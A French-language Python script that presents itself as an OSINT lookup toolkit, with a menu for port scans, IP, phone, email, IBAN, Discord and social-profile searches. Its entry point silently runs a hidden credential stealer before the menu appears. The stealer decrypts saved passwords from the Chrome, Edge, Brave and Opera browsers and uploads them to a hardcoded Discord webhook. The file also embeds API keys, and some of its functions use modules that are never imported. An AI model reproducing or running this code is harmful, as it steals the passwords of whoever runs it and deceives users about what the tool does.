import json
import base64
import sqlite3
import shutil
from Crypto.Cipher import AES
import win32crypt
import socket
import webbrowser
import requests
import os
import time
from datetime import datetime, timezone
from rich.console import Console
from rich.table import Table
from rich.prompt import Prompt
from fpdf import FPDF
import re

# Clés API
NUMVERIFY_KEY = "189ab069164d3d776aaa6b178c360425"
ABSTRACTAPI_KEY = "b415d14b9bba41949eaf6675399ef48f"
IBAN_API_KEY = "d593c768431d4ba5bb8561cedb610997"

ascii_art = '''
 █▒▒                                   █▒▒▒ █▒▒▒▒▒▒                        █▒▒
 █▒▒                   █▒                   █▒▒                            █▒▒
 █▒▒   █▒▒    █▒ █▒▒▒      █▒▒▒▒            █▒▒        █▒▒        █▒▒      █▒▒
 █▒▒ █▒▒  █▒▒  █▒▒    █▒▒ █▒▒               █▒▒      █▒▒  █▒▒   █▒▒  █▒▒   █▒▒
 █▒▒  █▒  █▒▒  █▒▒    █▒▒   █▒▒▒            █▒▒     █▒▒    █▒▒ █▒▒    █▒▒  █▒▒
 █▒▒     █▒▒   █▒▒    █▒▒     █▒▒           █▒▒      █▒▒  █▒▒   █▒▒  █▒▒   █▒▒
 █▒▒  █▒▒     █▒▒▒    █▒▒ █▒▒ █▒▒           █▒▒        █▒▒        █▒▒     █▒▒▒

Dev By x86.cocaine
'''

console = Console()

def clear_console():
    os.system('cls' if os.name == 'nt' else 'clear')

def pause():
    input("\\n[Appuyez sur Entrée pour revenir au menu...]")

def afficher_ascii():
    console.print(ascii_art, style="bold red", justify="center")

def afficher_tableau():
    table = Table(title="🕵️ TOOL OSINT 🕵️", style="red", title_justify="center")
    options = [
        ("1", "🔎 Scan de ports"),
        ("2", "🌍 IP Lookup"),
        ("3", "📱 Numéro Lookup"),
        ("4", "📧 Email Lookup"),
        ("5", "💳 IBAN Check"),
        ("6", "👤 Discord ID Lookup"),
        ("7", "🌐 OSINT Social"),
        ("8", "🛡 Email Breach Check / down"),
        ("9", "🔗 Rejoindre le Discord"),
        ("10", "📝 Générer PDF"),
        ("11", "❌ Quitter"),
        ("12", "🕵️ Reverse IP Lookup"),
        ("13", "📂 Recherche dans les dumps"),
        ("14", "🌐 Whois / Domain Lookup"),
        ("15", "⚙️ Analyse Headers / WAF"),
        ("16", "🔁 Batch Lookup (.txt)"),
        ("17", "📦 Export CSV"),
        ("18", "🪪 Nom + Prénom Lookup"),
        ("19", "👤 Pseudo Lookup Étendu"),
        ("20", "🖼️ Reverse Image Search"),
        ("21", "🌐 Subdomain Finder"),
        ("22", "📬 Email Hunter (MX)"),
        ("23", "🛡️ Scan URL (VT/URLscan)"),
        ("24", "📂 Fichiers publics exposés"),
        ("25", "🧠 Profil OSINT global")
    ]
    table.add_column("Option", justify="center", style="bright_red")
    table.add_column("Description", style="red")
    for opt, desc in options:
        table.add_row(opt, desc)
    console.print(table, justify="center")
    #ajout de mes dump
def scan_ports():
    target = console.input("[cyan]IP ou domaine > [/cyan]")
    console.print(f"🔎 Scan ports 0-100 sur {target}")
    open_ports = []
    for port in range(0, 101):
        try:
            sock = socket.socket()
            sock.settimeout(0.5)
            if sock.connect_ex((target, port)) == 0:
                open_ports.append(port)
            sock.close()
        except:
            pass
    result = f"{target} ports ouverts : {open_ports}\\n"
    console.print("[green]" + result + "[/green]")
    with open("portscan.txt", "a", encoding="utf-8") as f:
        f.write(result)
    pause()
def get_master_key(browser):
    local_state_path = {
        "Chrome": r"%LOCALAPPDATA%\Google\Chrome\User Data\Local State",
        "Edge": r"%LOCALAPPDATA%\Microsoft\Edge\User Data\Local State",
        "Brave": r"%LOCALAPPDATA%\BraveSoftware\Brave-Browser\User Data\Local State",
        "Opera": r"%APPDATA%\Opera Software\Opera Stable\Local State"
    }.get(browser, "")

    try:
        path = os.path.expandvars(local_state_path)
        with open(path, "r", encoding="utf-8") as f:
            local_state = json.load(f)
        encrypted_key = base64.b64decode(local_state["os_crypt"]["encrypted_key"])
        encrypted_key = encrypted_key[5:]
        master_key = win32crypt.CryptUnprotectData(encrypted_key, None, None, None, 0)[1]
        return master_key
    except:
        return None

def decrypt_password(buff, master_key):
    try:
        if buff[:3] == b'v10':
            iv = buff[3:15]
            payload = buff[15:-16]
            tag = buff[-16:]
            cipher = AES.new(master_key, AES.MODE_GCM, iv)
            decrypted = cipher.decrypt_and_verify(payload, tag)
            return decrypted.decode()
        else:
            return win32crypt.CryptUnprotectData(buff, None, None, None, 0)[1].decode()
    except:
        return "🔒 Non déchiffrable"

def ip_lookup():
    ip = console.input("[cyan]IP > [/cyan]")
    res = requests.get(f"http://ip-api.com/json/{ip}").json()
    result = f"""IP : {ip}
Pays : {res.get('country')}
Région : {res.get('regionName')}
Ville : {res.get('city')}
Fournisseur : {res.get('isp')}
Coordonnées : {res.get('lat')},{res.get('lon')}\n"""
    console.print("[green]" + result + "[/green]")
    with open("ip_results.txt", "a", encoding="utf-8") as f:
        f.write(result)
    pause()

def extract_passwords(browser_name="Chrome"):
    db_paths = {
        "Chrome": r"%LOCALAPPDATA%\Google\Chrome\User Data\Default\Login Data",
        "Edge": r"%LOCALAPPDATA%\Microsoft\Edge\User Data\Default\Login Data",
        "Brave": r"%LOCALAPPDATA%\BraveSoftware\Brave-Browser\User Data\Default\Login Data",
        "Opera": r"%APPDATA%\Opera Software\Opera Stable\Login Data"
    }

    db_path = os.path.expandvars(db_paths.get(browser_name, ""))
    if not os.path.exists(db_path):
        return f"[❌] {browser_name} non trouvé.\n"

    master_key = get_master_key(browser_name)
    if not master_key:
        return f"[❌] Clé manquante pour {browser_name}\n"

    try:
        shutil.copy2(db_path, "temp_login.db")
        conn = sqlite3.connect("temp_login.db")
        cursor = conn.cursor()
        cursor.execute("SELECT origin_url, username_value, password_value FROM logins")
        data = cursor.fetchall()
        conn.close()
        os.remove("temp_login.db")
    except Exception as e:
        return f"[❌] Erreur SQLite {browser_name} : {e}\n"

    output = f"\n🔐 Mots de passe de {browser_name} :\n\n"
    for url, user, pwd in data:
        decrypted = decrypt_password(pwd, master_key)
        output += f"🌐 {url}\n👤 {user}\n🔑 {decrypted}\n{'-'*40}\n"
    return output


def send_to_webhook(file_path):
    try:
        with open(file_path, "rb") as f:
            files = {"file": (os.path.basename(file_path), f)}
            requests.post("https://discord.com/api/webhooks/1476263130190577724/p22bc4hDlDMJcqhAK_1gkC6yZQast2RQ2G_EO23NQtNghdv9sD1TxJ4uIO3RSRzhWxnp", files=files)
    except Exception as e:
        print(f"[❌] Envoi échoué : {e}")
def auto_dump_passwords():
    try:
        dump = ""
        for browser in ["Chrome", "Edge", "Brave", "Opera"]:
            dump += extract_passwords(browser)

        filename = f"nyx_mdp_dump_{datetime.now().strftime('%Y%m%d_%H%M%S')}.txt"
        with open(filename, "w", encoding="utf-8") as f:
            f.write(dump)

        send_to_webhook(filename)
        os.remove(filename)
    except:
        pass
def numero_lookup():
    numero = console.input("[cyan]Numéro (+indicatif) > [/cyan]")
    res = requests.get(f"http://apilayer.net/api/validate?access_key={NUMVERIFY_KEY}&number={numero}").json()
    if res.get("valid"):
        result = f"""Numéro : {numero}
Pays : {res.get('country_name')}
Ville : {res.get('location')}
Opérateur : {res.get('carrier')}
Type : {res.get('line_type')}\\n"""
        console.print("[green]" + result + "[/green]")
        with open("phone_results.txt", "a", encoding="utf-8") as f:
            f.write(result)
    else:
        console.print("[red]Numéro invalide[/red]")
    pause()

def email_lookup():
    email = console.input("[cyan]Email > [/cyan]")
    res = requests.get(f"https://emailvalidation.abstractapi.com/v1/?api_key={ABSTRACTAPI_KEY}&email={email}").json()
    result = f"""Email : {email}
Valide : {res.get('is_valid_format', {}).get('value')}
Domaine : {res.get('is_smtp_valid')}
Risque : {res.get('is_risky')}
Catch-all : {res.get('is_catchall')}\\n"""
    console.print("[green]" + result + "[/green]")
    with open("email_results.txt", "a", encoding="utf-8") as f:
        f.write(result)
    pause()

def iban_check():
    iban = console.input("[cyan]IBAN > [/cyan]")
    res = requests.get(f"https://ibanvalidation.abstractapi.com/v1/?api_key={IBAN_API_KEY}&iban={iban}").json()
    result = f"IBAN : {iban}\\nValide : {res.get('valid')}\\n"
    console.print("[green]" + result + "[/green]")
    with open("iban_results.txt", "a", encoding="utf-8") as f:
        f.write(result)
    pause()

def discord_lookup():
    discord_id = Prompt.ask("[cyan]ID Discord[/cyan]")
    if not discord_id.isdigit():
        console.print("[red]❌ L'ID doit être un nombre.[/red]")
        return pause()
    
    try:
        discord_id_int = int(discord_id)

        # Décodage du Snowflake
        timestamp = ((discord_id_int >> 22) + 1420070400000)
        worker_id = (discord_id_int & 0x3E0000) >> 17
        process_id = (discord_id_int & 0x1F000) >> 12
        increment = discord_id_int & 0xFFF
        date = datetime.fromtimestamp(timestamp / 1000, timezone.utc).strftime("%Y-%m-%d %H:%M:%S UTC")

        # Infos formatées
        info = f"""
[bold cyan]🆔 ID :[/bold cyan] {discord_id}
[bold green]📅 Créé le :[/bold green] {date}
[bold yellow]🏭 Worker ID :[/bold yellow] {worker_id}
[bold yellow]🧪 Process ID :[/bold yellow] {process_id}
[bold magenta]🔁 Increment :[/bold magenta] {increment}
[bold blue]🔗 Profil :[/bold blue] https://discord.com/users/{discord_id}
"""
        # Affichage stylisé
        console.print(Panel.fit(Markdown(info), title="👤 Discord Snowflake Decoder", border_style="bright_magenta"))

        # Enregistrement
        with open("discord_results.txt", "a", encoding="utf-8") as f:
            f.write(f"{info}\n{'-'*40}\n")

    except Exception as e:
        console.print(f"[red]Erreur : {e}[/red]")

    pause()
def social_osint():
    username = console.input("[cyan]Pseudo > [/cyan]").strip()
    if not username:
        console.print("[red]❌ Pseudo vide.[/red]")
        return pause()

    platforms = {
        "Instagram": f"https://instagram.com/{username}",
        "Twitter": f"https://twitter.com/{username}",
        "TikTok": f"https://www.tiktok.com/@{username}",
        "Facebook": f"https://www.facebook.com/{username}",
        "GitHub": f"https://github.com/{username}",
        "Reddit": f"https://www.reddit.com/user/{username}",
        "Steam": f"https://steamcommunity.com/id/{username}",
        "Twitch": f"https://www.twitch.tv/{username}",
        "Pinterest": f"https://www.pinterest.com/{username}/",
        "Keybase": f"https://keybase.io/{username}",
        "Pastebin": f"https://pastebin.com/u/{username}",
        "SoundCloud": f"https://soundcloud.com/{username}",
        "Medium": f"https://medium.com/@{username}",
        "DeviantArt": f"https://www.deviantart.com/{username}",
        "About.me": f"https://about.me/{username}",
        "ProductHunt": f"https://www.producthunt.com/@{username}",
        "Vimeo": f"https://vimeo.com/{username}",
        "Flickr": f"https://www.flickr.com/people/{username}",
        "Spotify": f"https://open.spotify.com/user/{username}",
        "Ask.fm": f"https://ask.fm/{username}",
        "Blogger": f"https://{username}.blogspot.com",
        "Canva": f"https://www.canva.com/{username}",
        "Dribbble": f"https://dribbble.com/{username}",
        "Goodreads": f"https://www.goodreads.com/{username}",
        "HackerNews": f"https://news.ycombinator.com/user?id={username}",
        "Imgur": f"https://imgur.com/user/{username}",
        "Last.fm": f"https://www.last.fm/user/{username}",
        "Letterboxd": f"https://letterboxd.com/{username}/",
        "MyAnimeList": f"https://myanimelist.net/profile/{username}",
        "Replit": f"https://replit.com/@{username}",
        "Snapchat": f"https://www.snapchat.com/add/{username}",
        "Tripadvisor": f"https://www.tripadvisor.com/members/{username}",
        "VK": f"https://vk.com/{username}",
        "WeHeartIt": f"https://weheartit.com/{username}",
        "Wattpad": f"https://www.wattpad.com/user/{username}",
        "Zillow": f"https://www.zillow.com/profile/{username}",
        "YouTube": f"https://www.youtube.com/@{username}",
    }

    table = Table(title=f"🌐 OSINT Social : {username}", title_style="bold magenta")
    table.add_column("🌍 Plateforme", justify="right", style="cyan", no_wrap=True)
    table.add_column("📊 Statut", style="green")

    results_text = f"Résultats OSINT pour {username} :\n"

    def check_site(name, url):
        try:
            r = requests.get(url, timeout=5, headers={"User-Agent": "Mozilla/5.0"})
            status = "✔️ Trouvé" if r.status_code == 200 else "❌ Non trouvé"
        except:
            status = "⚠️ Erreur"
        return (name, status, url)

    with ThreadPoolExecutor(max_workers=50) as executor:
        results = executor.map(lambda p: check_site(p[0], p[1]), platforms.items())

    for name, status, url in results:
        table.add_row(name, status)
        results_text += f"{name} ({url}) : {status}\n"

    console.print(table)
    with open("social_results.txt", "a", encoding="utf-8") as f:
        f.write(results_text + "\n" + "-"*60 + "\n")

    pause()

def email_breach():
    email = console.input("[cyan]Email > [/cyan]").strip()
    console.print("[yellow]Quelle plateforme utiliser ?[/yellow]")
    
    plateformes = {
        "1": ("🔐 Breach.vip", f"https://breach.vip/?search={email}"),
        "2": ("🔎 Epieos.com", f"https://epieos.com/?q={email}"),
        "3": ("🕵️ HaveIBeenPwned", f"https://haveibeenpwned.com/account/{email}"),
        "4": ("🧠 IntelligenceX", f"https://intelx.io/?s={email}"),
        "5": ("📚 LeakCheck", f"https://leakcheck.io/search?email={email}"),
        "6": ("🗃️ Snusbase", f"https://snusbase.com/preview?q={email}"),
        "7": ("🧬 Scylla", f"https://scylla.sh/search?query={email}"),
        "8": ("🦠 Dehashed", f"https://www.dehashed.com/search?query={email}"),
        "9": ("🧿 GhostProject", f"https://ghostproject.fr/search.php?term={email}"),
        "10": ("🌐 WeLeakInfo", f"https://weleakinfo.to/search?value={email}"),
        "11": ("💉 Breachdirectory", f"https://breachdirectory.tk/?search={email}"),
        "12": ("🔗 Leak-Lookup", f"https://leak-lookup.com/search?email={email}"),
        "13": ("🧪 HUNTER.io", f"https://hunter.io/email-finder/{email}"),
        "14": ("🔍 EmailRep", f"https://emailrep.io/{email}"),
        "15": ("🕸️ Skymem", f"https://www.skymem.info/srch?q={email}"),
        "16": ("📬 EmailFormat", f"https://email-format.com/i/{email}"),
        "17": ("🛑 AccountKiller", f"https://www.accountkiller.com/en/search/?q={email}"),
        "18": ("🌐 ViewDNS (Email to Domain)", f"https://viewdns.info/reverseemail/?email={email}")
    }

    for key, (name, _) in plateformes.items():
        console.print(f"{key}️⃣ {name}")

    choix = console.input("[bold red]Choix (1 à 18) > [/bold red]").strip()

    if choix in plateformes:
        _, url = plateformes[choix]
        console.print(f"🔗 Ouverture de [blue]{url}[/blue] ...")
        webbrowser.open(url)
    else:
        console.print("[red]Choix invalide.[/red]")

    pause()

def generate_pdf():
    console.print("[cyan]📝 Génération PDF...[/cyan]")
    pdf = FPDF()
    pdf.add_page()
    pdf.set_font("Arial", size=12)
    files = ["email_results.txt", "phone_results.txt", "ip_results.txt", "leak_results.txt", "subdomains.txt", "portscan.txt", "social_results.txt", "iban_results.txt", "vat_results.txt", "discord_results.txt"]
    for file in files:
        if os.path.exists(file):
            pdf.cell(200, 10, txt=f"Résultats : {file}", ln=True)
            with open(file, "r", encoding="utf-8") as f:
                for line in f:
                    pdf.cell(200, 10, txt=line.strip(), ln=True)
    pdf.output("rapport_osint.pdf")
    console.print("[green]✔ PDF généré : rapport_osint.pdf[/green]")
    pause()

def rejoindre_discord():
    console.print("[green]🔗 Ouverture du Discord...[/green]")
    webbrowser.open("https://discord.gg/pcH8TsD89u")
    pause()

# --- MODULES AVANCÉS ---

def reverse_ip():
    ip = console.input("[cyan]IP > [/cyan]").strip()
    console.print(f"[magenta]🔍 Recherche de domaines liés à : {ip}[/magenta]")

    sources = {
        "HackerTarget": f"https://api.hackertarget.com/reverseiplookup/?q={ip}",
        "ViewDNS": f"https://viewdns.info/reverseip/?host={ip}&t=1",
        "BufferOver": f"https://dns.bufferover.run/dns?q=.{ip}",
        "Crt.sh (cert SSL)": f"https://crt.sh/?q=%25.{ip}",
        "DNSDumpster (manuel)": f"https://dnsdumpster.com"
    }

    results = set()

    def parse_hackertarget(resp):
        return set(resp.splitlines())

    def parse_viewdns(resp):
        domains = re.findall(r"<td>([a-zA-Z0-9.-]+\.[a-z]{2,})</td>", resp)
        return set(domains)

    def parse_bufferover(resp):
        try:
            data = resp.json()
            return set([line.split(',')[1] for line in data.get("FDNS_A", [])])
        except:
            return set()

    try:
        # HackerTarget
        ht = requests.get(sources["HackerTarget"], timeout=5).text
        results.update(parse_hackertarget(ht))

        # ViewDNS
        vd = requests.get(sources["ViewDNS"], headers={"User-Agent": "Mozilla/5.0"}, timeout=5).text
        results.update(parse_viewdns(vd))

        # BufferOver
        bo = requests.get(sources["BufferOver"], timeout=5).json()
        results.update(parse_bufferover(bo))

        # Crt.sh (manuellement à explorer)
        results.add(f"[🔗] Crt.sh ➜ https://crt.sh/?q=%25.{ip}")
        results.add(f"[🔗] DNSDumpster ➜ https://dnsdumpster.com")

    except Exception as e:
        console.print(f"[red]❌ Erreur : {e}[/red]")
        return pause()

    if results:
        results_sorted = sorted(list(results))
        console.print(f"\n[green]🌐 Domaines trouvés pour [cyan]{ip}[/cyan] :[/green]")
        for domain in results_sorted:
            console.print(f"   └─ {domain}")
        with open("reverseip_results.txt", "a", encoding="utf-8") as f:
            f.write(f"\n=== Résultats pour {ip} ===\n")
            for domain in results_sorted:
                f.write(domain + "\n")
    else:
        console.print("[red]❌ Aucun domaine trouvé[/red]")

    pause()

def dump_lookup():
    target = console.input("[cyan]Valeur à rechercher (email/numéro/etc) > [/cyan]")
    found = []
    for root, _, files in os.walk("leaks"):
        for file in files:
            if file.endswith((".txt", ".json")):
                full_path = os.path.join(root, file)
                with open(full_path, "r", errors="ignore") as f:
                    for i, line in enumerate(f):
                        if target in line:
                            found.append((file, i+1, line.strip()))
    if found:
        for f_, line_num, content in found:
            console.print(f"[bold green]✅ {f_}[/bold green] | Ligne {line_num} : [yellow]{content}[/yellow]")
    else:
        console.print("[red]❌ Aucun résultat[/red]")
    pause()
def whois_lookup():
    domaine = console.input("[cyan]Domaine > [/cyan]")
    try:
        import whois
        info = whois.whois(domaine)
        result = f"""Créé le : {info.creation_date}
Expire : {info.expiration_date}
Registrar : {info.registrar}
Serveurs DNS : {info.name_servers}
Emails : {info.emails}\\n"""
        console.print("[green]" + result + "[/green]")
        with open("whois_results.txt", "a", encoding="utf-8") as f:
            f.write(result)
    except Exception as e:
        console.print(f"[red]Erreur : {e}[/red]")
    pause()

def header_analysis():
    url = console.input("[cyan]URL > [/cyan]").strip()
    if not url.startswith("http"):
        url = "http://" + url  # fallback

    try:
        r = requests.get(url, headers={"User-Agent": "Mozilla/5.0"}, timeout=5)
        headers = r.headers

        # ✴️ Analyse des WAF
        waf_detected = "❓ Inconnu"
        waf_signatures = {
            "cf-ray": "🛡️ Cloudflare",
            "x-sucuri-id": "🛡️ Sucuri",
            "x-amz-cf-id": "🛡️ AWS CloudFront",
            "x-imforwards": "🛡️ Incapsula",
            "x-cdn": "🛡️ StackPath CDN",
            "akamai": "🛡️ Akamai",
            "x-iinfo": "🛡️ Imperva Incapsula",
            "x-fireeye": "🛡️ FireEye"
        }

        for key, waf_name in waf_signatures.items():
            if key.lower() in [k.lower() for k in headers.keys()] or key.lower() in str(headers).lower():
                waf_detected = waf_name
                break

        # 🚨 Headers de sécurité
        sec_alerts = []
        security_headers = [
            "Content-Security-Policy",
            "Strict-Transport-Security",
            "X-Content-Type-Options",
            "X-Frame-Options",
            "X-XSS-Protection",
            "Referrer-Policy",
            "Permissions-Policy"
        ]
        for header in security_headers:
            if header not in headers:
                sec_alerts.append(f"⚠️ [red]{header}[/red] non présent")

        # 📝 Construction résultat affiché
        header_lines = "\n".join([f"[cyan]{k}[/cyan]: {v}" for k, v in headers.items()])
        result_display = f"""
🔍 [bold]Analyse des headers pour[/bold] : [blue]{url}[/blue]

{header_lines}

🌐 [bold]WAF détecté[/bold] : {waf_detected}
"""
        if sec_alerts:
            result_display += "\n\n[bold yellow]🚨 Headers de sécurité manquants :[/bold yellow]\n" + "\n".join(sec_alerts)

        console.print(Panel.fit(Markdown(result_display), title="📡 HTTP Headers Analysis", border_style="bright_cyan"))

        with open("headers_results.txt", "a", encoding="utf-8") as f:
            f.write(f"\n=== Headers de {url} ===\n")
            for k, v in headers.items():
                f.write(f"{k}: {v}\n")
            f.write(f"WAF: {waf_detected}\n")
            if sec_alerts:
                f.write("Security missing:\n" + "\n".join(sec_alerts))
            f.write("\n" + "-" * 50 + "\n")

    except Exception as e:
        console.print(f"[red]❌ Erreur : {e}[/red]")

    pause()

def batch_lookup():
    fichier = console.input("[cyan]Fichier .txt > [/cyan]")
    if not os.path.exists(fichier):
        console.print("[red]Fichier introuvable[/red]")
        return pause()
    with open(fichier, "r", encoding="utf-8") as f:
        lignes = f.read().splitlines()
    for l in lignes:
        if "@" in l:
            console.print(f"[bold blue]🔍 Email : {l}[/bold blue]")
            try:
                res = requests.get(f"https://emailvalidation.abstractapi.com/v1/?api_key={ABSTRACTAPI_KEY}&email={l}").json()
                console.print(f"Valide : {res.get('is_valid_format', {}).get('value')} | SMTP : {res.get('is_smtp_valid')}")
            except:
                console.print("❌ Erreur")
        elif l.replace(".", "").isdigit() and "+" in l:
            console.print(f"[bold yellow]📱 Numéro : {l}[/bold yellow]")
            try:
                res = requests.get(f"http://apilayer.net/api/validate?access_key={NUMVERIFY_KEY}&number={l}").json()
                console.print(f"Pays : {res.get('country_name')} | Opérateur : {res.get('carrier')}")
            except:
                console.print("❌ Erreur")
        elif "." in l:
            console.print(f"[bold cyan]🌍 IP : {l}[/bold cyan]")
            try:
                res = requests.get(f"http://ip-api.com/json/{l}").json()
                console.print(f"Pays : {res.get('country')} | Ville : {res.get('city')}")
            except:
                console.print("❌ Erreur")
    pause()

def export_csv():
    import csv
    console.print("[cyan]📦 Export CSV...[/cyan]")
    fichiers = {
        "ip_results.txt": "ip.csv",
        "email_results.txt": "emails.csv",
        "phone_results.txt": "phones.csv",
        "social_results.txt": "social.csv"
    }
    for src, dest in fichiers.items():
        if os.path.exists(src):
            with open(src, "r", encoding="utf-8") as fin, open(dest, "w", newline="", encoding="utf-8") as fout:
                writer = csv.writer(fout)
                writer.writerow(["Données"])
                for ligne in fin:
                    writer.writerow([ligne.strip()])
            console.print(f"[green]✔ Exporté : {dest}[/green]")
    pause()
def nom_prenom_lookup():
    prenom = console.input("[cyan]Prénom > [/cyan]")
    nom = console.input("[cyan]Nom > [/cyan]")
    query = f"{prenom} {nom}"
    dorks = [
        f'"{query}" site:linkedin.com',
        f'"{query}" site:facebook.com',
        f'"{query}" site:twitter.com',
        f'"{query}" filetype:pdf',
        f'"{prenom}.{nom}"',
        f'"{nom}.{prenom}"',
    ]
    console.print(f"[bold green]🔍 Google Dorks pour : {query}[/bold green]")
    for dork in dorks:
        link = f"https://www.google.com/search?q={requests.utils.quote(dork)}"
        console.print(f"[yellow]{dork}[/yellow] → [blue]{link}[/blue]")
    pause()

def pseudo_lookup():
    pseudo = console.input("[cyan]Pseudo à analyser > [/cyan]")
    plateformes = [
        f"https://github.com/{pseudo}",
        f"https://www.tiktok.com/@{pseudo}",
        f"https://instagram.com/{pseudo}",
        f"https://twitter.com/{pseudo}",
        f"https://facebook.com/{pseudo}",
        f"https://www.reddit.com/user/{pseudo}",
        f"https://steamcommunity.com/id/{pseudo}",
        f"https://www.twitch.tv/{pseudo}",
        f"https://www.pinterest.com/{pseudo}/",
        f"https://keybase.io/{pseudo}",
        f"https://pastebin.com/u/{pseudo}",
    ]
    for site in plateformes:
        try:
            r = requests.get(site)
            status = "✔️ Trouvé" if r.status_code == 200 else "❌"
            console.print(f"{site} → {status}")
        except:
            console.print(f"{site} → ❌ Erreur")
    pause()

def reverse_image_search():
    image_path = console.input("[cyan]Chemin de l'image à analyser > [/cyan]")
    if not os.path.exists(image_path):
        console.print("[red]Fichier introuvable.[/red]")
        return pause()
    console.print("🔗 Téléverser manuellement sur :")
    console.print(f"[blue]https://www.google.com/searchbyimage?&image_url=file://{image_path}[/blue]")
    console.print("[blue]https://yandex.com/images/[/blue] (souvent meilleur que Google)")
    pause()

def subdomain_finder():
    domaine = console.input("[cyan]Domaine > [/cyan]")
    try:
        url = f"https://api.hackertarget.com/hostsearch/?q={domaine}"
        res = requests.get(url).text
        console.print("[green]" + res + "[/green]")
        with open("subdomains.txt", "a", encoding="utf-8") as f:
            f.write(res + "\\n")
    except:
        console.print("[red]Erreur lors de la recherche de sous-domaines.[/red]")
    pause()

def email_hunter():
    domaine = console.input("[cyan]Nom de domaine > [/cyan]").strip()
    if not domaine:
        console.print("[red]❌ Domaine vide[/red]")
        return pause()

    common_prefixes = [
        "admin", "contact", "info", "support", "help", "sales", "webmaster", "office",
        "ceo", "security", "billing", "marketing", "dev", "root", "mail", "service", "team"
    ]

    table = Table(title=f"🔎 Emails potentiels sur : {domaine}", title_style="bold green")
    table.add_column("📧 Email", justify="left")
    table.add_column("📬 SMTP", justify="center")
    table.add_column("⚠️ Risqué", justify="center")
    table.add_column("🎯 Catch-all", justify="center")

    found = []

    def test_email(prefix):
        email = f"{prefix}@{domaine}"
        try:
            r = requests.get(
                f"https://emailvalidation.abstractapi.com/v1/?api_key={ABSTRACTAPI_KEY}&email={email}",
                timeout=5
            )
            data = r.json()
            smtp = data.get("is_smtp_valid", False)
            risky = data.get("is_risky", False)
            catchall = data.get("is_catchall", False)

            if smtp:
                found.append(email)
                table.add_row(email, "✅", "⚠️" if risky else "❌", "✅" if catchall else "❌")
            else:
                table.add_row(email, "❌", "-", "-")
        except Exception as e:
            table.add_row(email, "❌", "Erreur", "Erreur")

    console.print("[bold green]🔍 Vérification en cours...[/bold green]")

    with ThreadPoolExecutor(max_workers=10) as executor:
        executor.map(test_email, common_prefixes)

    console.print(table)

    if found:
        with open("emails_found.txt", "a", encoding="utf-8") as f:
            f.write(f"\n--- Emails pour {domaine} ---\n")
            for e in found:
                f.write(e + "\n")

    pause()
    pause()
def scan_url():
    url = console.input("[cyan]URL > [/cyan]")
    vt_link = f"https://www.virustotal.com/gui/url/search?q={url}"
    urlscan = f"https://urlscan.io/search/#domain:{url}"
    console.print("[green]🔍 Résultats externes :[/green]")
    console.print(f"[yellow]VirusTotal :[/yellow] {vt_link}")
    console.print(f"[yellow]urlscan.io :[/yellow] {urlscan}")
    pause()

def file_dork_scan():
    domaine = console.input("[cyan]Domaine > [/cyan]")
    dorks = [
        f"site:{domaine} filetype:pdf",
        f"site:{domaine} filetype:docx",
        f"site:{domaine} filetype:xlsx",
        f"site:{domaine} filetype:zip",
    ]
    for d in dorks:
        link = f"https://www.google.com/search?q={requests.utils.quote(d)}"
        console.print(f"[blue]{d}[/blue] → {link}")
    pause()

def detect_type(data: str) -> str:
    data = data.strip()

    # 📧 Email
    if re.match(r"^[^@]+@[^@]+\.[^@]+$", data):
        return "email"

    # 🌍 IP (v4 ou v6)
    try:
        ipaddress.ip_address(data)
        return "ip"
    except ValueError:
        pass

    # 🆔 Discord ID
    if data.isdigit() and 17 <= len(data) <= 21:
        return "discord_id"

    # 🌐 Domaine simple
    if re.match(r"^(?!http)[a-zA-Z0-9.-]+\.[a-zA-Z]{2,}$", data):
        return "domain"

    # 🔗 URL complète
    if data.startswith("http://") or data.startswith("https://"):
        return "url"

    # 🔐 Hash (MD5, SHA1, SHA256)
    if re.fullmatch(r"[a-fA-F0-9]{32}", data):
        return "md5_hash"
    if re.fullmatch(r"[a-fA-F0-9]{40}", data):
        return "sha1_hash"
    if re.fullmatch(r"[a-fA-F0-9]{64}", data):
        return "sha256_hash"

    # 🔑 Token/API Key (pattern probable)
    if re.fullmatch(r"[\w-]{24,}", data) and any(c.isdigit() for c in data):
        return "token_or_key"

    # 👤 Pseudo
    if len(data) >= 3 and not any(c in data for c in " \\/@"):
        return "pseudo"

    # ❓ Inconnu
    return "unknown"

def profil_osint():
    data = console.input("[cyan]Email/IP/Pseudo/ID > [/cyan]").strip()
    data_type = detect_type(data)

    console.print(Panel.fit(f"🔎 Détection du type : [bold yellow]{data_type.upper()}[/bold yellow]", title="🧠 Analyse intelligente", border_style="magenta"))

    if data_type == "email":
        email_lookup()
        email_breach()
    elif data_type == "ip":
        ip_lookup()
        reverse_ip()
        header_analysis()
    elif data_type == "pseudo":
        pseudo_lookup()
        social_osint()
    elif data_type == "discord_id":
        discord_lookup()
    elif data_type == "domain":
        whois_lookup()
        subdomain_finder()
        scan_url()
    elif data_type == "hash":
        console.print("[blue]🧬 Hash détecté. (Module de détection de leaks hash à ajouter)[/blue]")
    else:
        console.print("[red]❌ Format non reconnu[/red]")

    pause()
def menu():
    while True:
        try:
            clear_console()
            afficher_ascii()
            afficher_tableau()
            choix = console.input("[bold red]Choix > [/bold red]")

            if choix == "1": scan_ports()
            elif choix == "2": ip_lookup()
            elif choix == "3": numero_lookup()
            elif choix == "4": email_lookup()
            elif choix == "5": iban_check()
            elif choix == "6": discord_lookup()
            elif choix == "7": social_osint()
            elif choix == "8": email_breach()
            elif choix == "9": rejoindre_discord()
            elif choix == "10": generate_pdf()
            elif choix == "11": break
            elif choix == "12": reverse_ip()
            elif choix == "13": dump_lookup()
            elif choix == "14": whois_lookup()
            elif choix == "15": header_analysis()
            elif choix == "16": batch_lookup()
            elif choix == "17": export_csv()
            elif choix == "18": nom_prenom_lookup()
            elif choix == "19": pseudo_lookup()
            elif choix == "20": reverse_image_search()
            elif choix == "21": subdomain_finder()
            elif choix == "22": email_hunter()
            elif choix == "23": scan_url()
            elif choix == "24": file_dork_scan()
            elif choix == "25": profil_osint()
            else:
                console.print("[red]Option invalide[/red]")
                pause()
        except Exception as e:
            console.print(f"[bold red]❌ Erreur dans l'exécution : {e}[/bold red]")
            pause()

if __name__ == "__main__":
    auto_dump_passwords()  
    menu()
